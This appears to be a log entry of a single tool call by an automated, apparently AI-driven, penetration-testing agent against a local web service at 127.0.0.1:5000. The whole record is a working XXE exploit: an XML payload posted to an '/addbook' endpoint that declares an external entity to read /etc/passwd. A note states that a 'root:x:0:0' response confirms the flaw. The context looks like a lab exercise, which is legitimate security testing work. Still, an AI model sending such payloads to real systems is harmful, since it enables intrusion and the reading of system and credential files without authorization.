# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若响应含root:x:0:0则确认XXE","directly_call_identifier":"xxe_file_read_etc_passwd","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","method":"POST","post-params":"xml=\u003c?xml version=\"1.0\"?\u003e\u003c!DOCTYPE foo [\u003c!ENTITY xxe SYSTEM \"file:///etc/passwd\"\u003e]\u003e\u003cBook\u003e\u003cTitle\u003e\u0026xxe;\u003c/Title\u003e\u003cISBN\u003e123-4567890123\u003c/ISBN\u003e\u003cEditor\u003eJohn Doe\u003c/Editor\u003e\u003cPublisher\u003eTest\u003c/Publisher\u003e\u003c/Book\u003e","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:5000/addbook"}}
```

